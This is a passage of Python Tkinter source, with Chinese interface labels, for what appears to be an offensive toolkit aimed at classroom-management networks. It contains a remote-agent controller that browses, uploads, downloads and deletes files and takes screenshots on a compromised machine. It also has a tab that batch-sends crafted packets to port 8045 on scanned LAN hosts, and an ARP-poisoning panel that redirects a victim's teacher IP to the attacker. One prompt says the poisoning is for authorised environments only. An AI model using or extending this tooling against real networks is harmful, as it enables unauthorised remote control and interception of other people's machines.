        self._alog("Agent 在线: %s" % greeting, "done")
        self._append_out("[已连接] %s\n" % greeting)
        self._start_watch()
        self._refresh(initial=True)

    def _start_watch(self):
        self._watch_stop.clear()

        def loop():
            while not self._watch_stop.wait(5.0):
                agent = self.agent
                if agent is None:
                    return
                if not agent.ping(3.0):
                    self.app.bg.post(self._on_lost)
                    return
        threading.Thread(target=loop, name="agent-watch", daemon=True).start()

    def _on_lost(self):
        self._agent_state("● 连接已断开", "#b00020")
        self._alog("Agent 心跳失败，连接已断开（可重新投放）", "err")
        self.btn_bye.config(state="disabled")
        self.agent = None

    def cancel_deploy(self):
        self._watch_stop.set()
        self._deploying = False
        if self.session is not None:
            self.session.stop()
            self.session = None
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 已取消", "#666666")
        self._alog("已取消投放并关闭本地服务", "warn")

    def disconnect(self):
        self._watch_stop.set()
        if self.agent is not None:
            try:
                self.agent.bye()
                self.agent.close()
            except Exception:
                pass
        self.agent = None
        if self.session is not None:
            self.session.stop(close_agent=False)
            self.session = None
        self.btn_bye.config(state="disabled")
        self.btn_deploy.config(state="normal")
        self._agent_state("● 未连接", "#666666")
        self._alog("已断开 Agent 连接", "info")

    # ---- 通用执行封装 --------------------------------------------------
    def _need(self):
        if self.agent is None or not getattr(self.agent, "alive", True):
            self.log.log("Agent 未连接，请先投放", "err")
            self._agent_state("● 未连接", "#666666")
            return False
        return True

    def _run(self, fn, on_done=None):
        def work():
            return fn()
        self.app.bg.submit(work, on_done=on_done,
                           on_error=lambda exc: self._alog("失败: %s" % exc, "err"))

    # ---- 文件操作 ------------------------------------------------------
    def _enter_path(self):
        self._refresh()

    def _refresh(self, initial=False):
        if not self._need():
            return
        path = self.v_remote_path.get().strip()
        if initial and not path:
            path = self.agent.pwd()
            self.v_remote_path.set(path)
        agent = self.agent

        def work():
            if initial or not path:
                return agent.pwd(), agent.ls(agent.pwd())
            return path, agent.ls(path)

        self._run(work, on_done=self._fill_files)

    def _fill_files(self, payload):
        path, entries = payload
        self._cur_path = path
        self.v_remote_path.set(path)
        self._entries = {}
        self.tree_files.delete(*self.tree_files.get_children())
        for idx, entry in enumerate(entries):
            iid = "f%d" % idx
            self._entries[iid] = entry
            self.tree_files.insert("", "end", iid=iid, values=(
                entry["name"],
                "目录" if entry["dir"] else S.natural_size(entry["size"]),
                S.ticks_to_str(entry["ticks"])))
        self.lbl_files.config(text="%s · %d 项（双击目录进入 / 双击文件下载）"
                              % (path, len(entries)))

    def _up_dir(self):
        if not self._need():
            return
        self.v_remote_path.set(S.remote_parent(self.v_remote_path.get().strip()))
        self._refresh()

    def _selected_entry(self, quiet=True):
        sel = self.tree_files.selection()
        if not sel:
            if not quiet:
                self._alog("请先在列表里选中一项", "warn")
            return None
        return self._entries.get(sel[0])

    def _selected_remote(self):
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return None
        return S.remote_join(self._cur_path, entry["name"])

    def _open_selected(self, _evt=None):
        entry = self._selected_entry()
        if entry is None:
            return
        if entry["dir"]:
            self.v_remote_path.set(S.remote_join(self._cur_path, entry["name"]))
            self._refresh()
        else:
            self._download()

    def _download(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        entry = self._selected_entry()
        local = filedialog.asksaveasfilename(initialfile=entry["name"])
        if not local:
            return
        agent = self.agent
        size = entry["size"]
        self._xfer_start("下载 %s (%s)" % (entry["name"], S.natural_size(size)))
        self._run(lambda: agent.download(remote, local, size=size,
                                        progress=self._progress),
                  on_done=lambda n: self._xfer_done("下载完成 %s，%s"
                                                    % (local, S.natural_size(n))))

    def _upload(self):
        if not self._need():
            return
        local = filedialog.askopenfilename()
        if not local:
            return
        name = os.path.basename(local)
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._xfer_start("上传 %s → %s" % (name, remote))
        self._run(lambda: agent.put_file(local, remote, progress=self._progress),
                  on_done=lambda n: self._after_upload(n, remote))

    def _after_upload(self, sent, remote):
        self._xfer_done("上传完成 %s，%s" % (remote, S.natural_size(sent)))
        self._refresh()

    def _mkdir(self):
        if not self._need():
            return
        name = self._ask("新建目录", "目录名")
        if not name:
            return
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._run(lambda: agent.op("MKDIR", remote),
                  on_done=lambda _r: self._op_done("已创建 %s" % remote))

    def _rename(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        new = self._ask("重命名", "新名称", initial=entry["name"])
        if not new or new == entry["name"]:
            return
        src = S.remote_join(self._cur_path, entry["name"])
        dst = S.remote_join(self._cur_path, new)
        if not self.app.confirm("重命名\n%s\n→ %s" % (src, dst)):
            return
        agent = self.agent
        self._run(lambda: agent.op("REN", src, dst),
                  on_done=lambda _r: self._op_done("已重命名为 %s" % dst))

    def _copy_to(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        target_dir = self._ask("复制到", "目标目录", initial=self._cur_path)
        if not target_dir:
            return
        if not self.app.confirm("复制\n%s\n→ %s" % (remote, target_dir)):
            return
        agent = self.agent
        self._run(lambda: agent.op("CP", remote, target_dir),
                  on_done=lambda _r: self._op_done("已复制到 %s" % target_dir))

    def _delete(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        remote = S.remote_join(self._cur_path, entry["name"])
        kind = "目录（含全部内容）" if entry["dir"] else "文件"
        if not self.app.confirm("删除%s\n%s\n\n此操作不可恢复，确定继续？" % (kind, remote)):
            return
        agent = self.agent
        self._run(lambda: agent.op("RM", remote),
                  on_done=lambda _r: self._after_delete(remote))

    def _after_delete(self, remote):
        self._op_done("已删除 %s" % remote)
        self._refresh()

    def _shot(self):
        if not self._need():
            return
        path = filedialog.asksaveasfilename(defaultextension=".png",
                                            initialfile="screen.png",
                                            filetypes=[("PNG", "*.png")])
        if not path:
            return
        agent = self.agent
        self._run(lambda: agent.shot(),
                  on_done=lambda data: self._after_shot(path, data))

    def _after_shot(self, path, data):
        with open(path, "wb") as fh:
            fh.write(data)
        self._alog("截图已保存 %s (%s)" % (path, S.natural_size(len(data))), "done")

    def _copy_remote(self):
        remote = self._selected_remote()
        if not remote:
            return
        self.clipboard_clear()
        self.clipboard_append(remote)
        self._alog("已复制路径 %s" % remote, "info")

    def _op_done(self, text):
        self._alog(text, "done")
        self._append_out("[ok] %s\n" % text)

    def _ask(self, title, prompt, initial=""):
        from tkinter import simpledialog
        return simpledialog.askstring(title, prompt, initialvalue=initial,
                                      parent=self.winfo_toplevel())

    def _xfer_start(self, text):
        self._xfer_busy = True
        self.prog.configure(value=0)
        self.lbl_xfer.config(text=text + " …")

    def _progress(self, done, total):
        pct = 0 if not total else int(done * 100.0 / total)
        text = "%s / %s" % (S.natural_size(done), S.natural_size(total))
        self.app.bg.post(lambda: (self.prog.configure(value=pct),
                                  self.lbl_xfer.config(text="传输中 %d%%  %s" % (pct, text))))

    def _xfer_done(self, text):
        self._xfer_busy = False
        self.prog.configure(value=100)
        self.lbl_xfer.config(text=text)
        self._alog(text, "done")


class Liss8045Tab(ttk.Frame):
    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=4)
        self.app = app
        left = ttk.Frame(self)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))

        # 与 9030 页一致：目标与批量合并成一个输入框（单发取第一个，批量发全部）
        self.v_host = tk.StringVar(value="127.0.0.1")
        self.v_batch = self.v_host
        ttk.Label(left, text="目标/批量").grid(row=0, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_target = ttk.Entry(left, textvariable=self.v_host, width=22)
        self.e_target.grid(row=0, column=1, sticky="we", pady=2)
        ttk.Button(left, text="扫描局域网…", command=self.scan_lan).grid(
            row=0, column=2, sticky="w", padx=(4, 0))

        self.v_workers = tk.StringVar(value="16")
        ttk.Label(left, text="批量并发").grid(row=1, column=0, sticky="w", padx=(0, 6), pady=2)
        self.e_workers = ttk.Entry(left, textvariable=self.v_workers, width=6)
        self.e_workers.grid(row=1, column=1, sticky="w", pady=2)

        self.lbl_batch = ttk.Label(left, text="", foreground="#666666")
        self.lbl_batch.grid(row=2, column=0, columnspan=3, sticky="w")
        self.table = CommandTable(left, [(c["type"], c["desc"], c["risk"]) for c in L.COMMANDS],
                                  on_select=self._select)
        self.table.grid(row=3, column=0, columnspan=3, sticky="nsew", pady=4)
        left.rowconfigure(3, weight=1)
        left.columnconfigure(1, weight=1)
        self.v_host.trace_add("write", lambda *_a: self._update_batch_hint())

        mid = ttk.Frame(self)
        mid.grid(row=0, column=1, sticky="nsew", padx=(0, 6))
        mid.columnconfigure(0, weight=1)

        # 1) 参数：当前命令的字段
        self.form_holder = ttk.LabelFrame(mid, text="参数", padding=6)
        self.form_holder.grid(row=0, column=0, sticky="we")
        self.form = None

        # 2) 报文正文：参数详情放下面
        body_box = ttk.LabelFrame(mid, text="报文正文", padding=4)
        body_box.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        body_box.rowconfigure(0, weight=1)
        body_box.columnconfigure(0, weight=1)
        mid.rowconfigure(1, weight=1)
        self.preview = tk.Text(body_box, height=10, wrap="word", font=("Consolas", 9))
        self.preview.grid(row=0, column=0, sticky="nsew")
        self.lbl_size = ttk.Label(mid, text="", foreground="#666666")
        self.lbl_size.grid(row=2, column=0, sticky="w", pady=(2, 0))

        right = ttk.Frame(self)
        right.grid(row=0, column=2, sticky="nsew")
        right.columnconfigure(0, weight=1)
        right.rowconfigure(1, weight=1)

        # 发送报文：动作紧贴日志上方
        send_box = ttk.LabelFrame(right, text="发送报文", padding=4)
        send_box.grid(row=0, column=0, sticky="we")
        line1 = ttk.Frame(send_box)
        line1.pack(fill="x")
        ttk.Button(line1, text="发送", command=self.send).pack(side="left")
        ttk.Button(line1, text="发送到批量", command=self.send_batch).pack(side="left", padx=4)
        self.v_want = tk.BooleanVar(value=True)
        ttk.Checkbutton(line1, text="等待回包", variable=self.v_want).pack(side="left", padx=6)
        line2 = ttk.Frame(send_box)
        line2.pack(fill="x", pady=(3, 0))
        ttk.Button(line2, text="一键探测回包", command=self.probe).pack(side="left")
        ttk.Label(line2, text="本机探针 → probe8045_output/", foreground="#666666",
                  wraplength=240, justify="left").pack(side="left", padx=(6, 0))

        log_box = ttk.LabelFrame(right, text="日志", padding=4)
        log_box.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        log_box.rowconfigure(0, weight=1)
        log_box.columnconfigure(0, weight=1)
        self.log = LogPanel(log_box, height=18)
        self.log.grid(row=0, column=0, sticky="nsew")
        ttk.Button(log_box, text="清空", command=self.log.clear).grid(
            row=1, column=0, sticky="e", pady=(2, 0))

        self.rowconfigure(0, weight=1)
        self.columnconfigure(1, weight=1)
        self.columnconfigure(2, weight=1)
        self._select(L.COMMANDS[0]["type"])
        self._update_batch_hint()

    def _targets(self):
        """解析「目标/批量」输入框里的全部目标。"""
        return NET.parse_targets(self.v_host.get().strip())

    def _batch_targets(self):
        return self._targets()

    def _batch_workers(self):
        try:
            return max(1, min(128, int(self.v_workers.get())))
        except (AttributeError, ValueError):
            return 16

    def _update_batch_hint(self):
        try:
            targets = self._batch_targets()
            if len(targets) <= 1:
                text = "将发送到 1 个目标（单发）"
            else:
                text = "共 %d 个目标：单发只发第一个，批量全发，并发 %d" % (
                    len(targets), self._batch_workers())
            if any(":" in t for t in targets):
                text += "（只填主机/IP，端口固定 8045）"
            self.lbl_batch.config(text=text)
        except Exception as exc:
            self.lbl_batch.config(text="目标解析失败: %s" % exc)

    def _first_target(self, who):
        """单发/探针取第一个目标；多个目标时提示改用批量。"""
        try:
            targets = self._targets()
        except Exception as exc:
            self.log.log("目标解析失败: %s" % exc, "err")
            return None
        if not targets:
            self.log.log("请先填写目标 IP", "err")
            return None
        if len(targets) > 1:
            self.log.log("已填 %d 个目标，%s只针对第一个 %s（全部发送请用「发送到批量」）" % (
                len(targets), who, targets[0]), "warn")
        return targets[0]

    def scan_lan(self):
        def use(hosts):
            if not hosts:
                return
            self.v_host.set(", ".join(hosts))
            self.log.log("扫描选中 %d 台，已填入「目标/批量」" % len(hosts), "done")
        ScanDialog(self.winfo_toplevel(), use, title="扫描局域网 → 8045 批量",
                   defaults={"mode": "udp8045"})

    def send_batch(self):
        try:
            obj = LS.build_payload(self.current, self.form.get())
        except Exception as exc:
            self.log.log(str(exc), "err")
            return
        targets = self._batch_targets()
        if not targets:
            self.log.log("没有目标", "err")
            return
        want = bool(self.v_want.get()) and bool(self.current.get("replies"))

        workers = self._batch_workers()
        self._batch_t0 = time.time()
        self.log.log("批量发送：%d 个目标，并发 %d" % (len(targets), workers), "info")

        def work():
            return LS.send_many(targets, 8045, obj, timeout=1.2,
                                want_reply=want, workers=workers, drain=False)
        self.app.bg.submit(
            work,
            on_done=lambda rows: self._after_batch(rows, want),
            on_error=lambda exc: self.log.log("批量发送失败: %s" % exc, "err"))

    def _after_batch(self, rows, want):
        ok = fail = replies = 0
        for host, res in rows:
            if res["error"]:
                fail += 1
                self.log.log("→ %s 失败: %s" % (host, res["error"]), "err")
                continue
            ok += 1
            self.log.log("→ %s %s (%d B)" % (host, self.current["type"], res["bytes"]), "done")
            for rep in res["replies"]:
                replies += 1
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "info")
            if want and not res["replies"]:
                self.log.log("   ← %s 无回包（超时）" % host, "warn")
        cost = ""
        if getattr(self, "_batch_t0", None):
            cost = "，耗时 %.1f s" % (time.time() - self._batch_t0)
            self._batch_t0 = None
        self.log.log("批量完成: %d 个目标，成功 %d，失败 %d，回包 %d%s" % (
            len(rows), ok, fail, replies, cost), "done" if not fail else "warn")

    def _select(self, name):
        cmd = L.get(name) or L.COMMANDS[0]
        for w in self.form_holder.winfo_children():
            w.destroy()
        self.form = FormBuilder(self.form_holder, cmd["fields"])
        self.form.pack(fill="x")
        self.current = cmd
        for var in self.form.vars.values():
            var.trace_add("write", lambda *_a: self._preview())
        self._preview()

    def _preview(self):
        try:
            obj = LS.build_payload(self.current, self.form.get())
            self.preview.delete("1.0", "end")
            self.preview.insert("1.0", json.dumps(obj, ensure_ascii=False, indent=2))
            ok, size, msg = LS.check_payload(obj)
            self.lbl_size.config(text="%d / %d 字节 %s" % (size, LS.MAX_PAYLOAD, "" if ok else msg),
                                 foreground="#1e7b34" if ok else "#b00020")
        except Exception as exc:
            self.lbl_size.config(text=str(exc), foreground="#b00020")

    def send(self):
        try:
            obj = LS.build_payload(self.current, self.form.get())
        except Exception as exc:
            self.log.log(str(exc), "err")
            return
        host = self._first_target("单发")
        if host is None:
            return
        want = bool(self.v_want.get()) and bool(self.current.get("replies"))
        label = self.current["type"]

        def work():
            return LS.send_one(host, 8045, obj, timeout=1.2, want_reply=want,
                               drain=False)

        def done(res):
            if res["error"]:
                self.log.log("发送失败: %s" % res["error"], "err")
                return
            self.log.log("→ %s (%d B)" % (label, res["bytes"]), "info")
            for rep in res["replies"]:
                self.log.log("   ← %s %r" % (rep["from"], rep["text"]), "done")
            if not res["replies"] and want:
                self.log.log("   ← 无回包", "warn")

        self.app.bg.submit(work, on_done=done,
                           on_error=lambda exc: self.log.log("发送失败: %s" % exc, "err"))

    def probe(self):
        host = self._first_target("探针")
        if host is None:
            return

        def work():
            return LS.probe(out_dir=os.path.abspath("probe8045_output"),
                            host=host, on_log=None)
        self.app.bg.submit(work, on_done=lambda s: self.log.log(
            "探针完成: %s（详见 probe8045_output/summary.md）" % (s or {}).get("status"), "done"),
            on_error=lambda e: self.log.log("探针失败: %s" % e, "err"))


class ArpTab(ttk.Frame):
    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        left = ttk.LabelFrame(self, text="二层投毒（需 root）", padding=6)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))
        self.v_iface = tk.StringVar(value="eth0")
        self.v_vip = tk.StringVar(value="10.13.0.57")
        self.v_vmac = tk.StringVar(value="02:00:00:00:00:0b")
        self.v_tip = tk.StringVar(value="10.13.0.200")
        self.v_tmac = tk.StringVar(value="02:00:00:00:00:0c")
        self.v_int = tk.StringVar(value="2")
        self.v_count = tk.StringVar(value="10")
        for i, (label, var) in enumerate([("接口", self.v_iface), ("受害 IP", self.v_vip),
                                          ("受害 MAC", self.v_vmac), ("教师 IP", self.v_tip),
                                          ("教师 MAC", self.v_tmac), ("间隔秒", self.v_int),
                                          ("次数(0=持续)", self.v_count)]):
            labeled_entry(left, label, var, width=20, row=i)
        btns = ttk.Frame(left)
        btns.grid(row=7, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Button(btns, text="试运行(dry)", command=self.dry).pack(side="left")
        ttk.Button(btns, text="投毒", command=self.poison).pack(side="left", padx=4)
        ttk.Button(btns, text="恢复", command=self.restore).pack(side="left")

        lab = ttk.LabelFrame(self, text="netns 实验（root）", padding=6)
        lab.grid(row=1, column=0, sticky="nwe", pady=(6, 0))
        self.v_out = tk.StringVar(value="/tmp/arp_lab.json")
        labeled_entry(lab, "结果 JSON", self.v_out, width=24, row=0)
        self.v_keep = tk.BooleanVar(value=False)
        ttk.Checkbutton(lab, text="保留 netns", variable=self.v_keep).grid(row=1, column=0, columnspan=2, sticky="w")
        ttk.Button(lab, text="运行实验", command=self.lab).grid(row=2, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Label(lab, text="复现 baseline → poison → restore 三段链路", foreground="#666666").grid(
            row=3, column=0, columnspan=2, sticky="w")

        right = ttk.LabelFrame(self, text="日志", padding=4)
        right.grid(row=0, column=1, rowspan=2, sticky="nsew")
        self.log = LogPanel(right, height=22)
        self.log.pack(fill="both", expand=True)
        ttk.Button(right, text="清空", command=self.log.clear).pack(anchor="e")
        self.rowconfigure(0, weight=1)
        self.columnconfigure(1, weight=1)

    def _log_async(self, text, tag="info"):
        """把日志切回主线程：工作线程里直接碰 Tk 会造成偶发假死/异常。"""
        self.app.bg.post(lambda: self.log.log(text, tag))

    def dry(self):
        try:
            frame = ARP.poison(self.v_iface.get(), self.v_vip.get(), self.v_vmac.get(),
                               self.v_tip.get(), attacker_mac=None, dry_run=True,
                               on_log=lambda t: self._log_async(t))
            self.log.log("ARP 帧 %d B: %s" % (len(frame), frame.hex()), "info")
        except Exception as exc:
            self.log.log("失败: %s" % exc, "err")

    def poison(self):
        if not self.app.confirm("ARP 投毒会把受害机的教师 IP 指到本机，仅限授权环境。继续？"):
            return
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip = self.v_tip.get()
        try:
            interval = float(self.v_int.get() or 2)
            count = int(self.v_count.get() or 0)
        except ValueError:
            interval, count = 2.0, 0

        def work():
            return ARP.poison(iface, vip, vmac, tip, interval=interval, count=count,
                              on_log=lambda t: self._log_async(t))
        self.app.bg.submit(work, on_done=lambda n: self.log.log("投毒结束，发送 %s 帧" % n, "done"),
                           on_error=lambda e: self.log.log("投毒失败: %s" % e, "err"))

    def restore(self):
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip, tmac = self.v_tip.get(), self.v_tmac.get()

        def work():
            return ARP.restore(iface, vip, vmac, tip, tmac,
                               on_log=lambda t: self._log_async(t))
        self.app.bg.submit(work, on_done=lambda n: self.log.log("恢复完成", "done"),
                           on_error=lambda e: self.log.log("恢复失败: %s" % e, "err"))

    def lab(self):
        out_path = self.v_out.get()
        keep = bool(self.v_keep.get())

        def work():
            return ARP.run_lab(out_path=out_path, keep=keep)
        self.app.bg.submit(work, on_done=lambda rc: self.log.log("实验结束 rc=%s" % rc, "done"),
                           on_error=lambda e: self.log.log("实验失败: %s" % e, "err"))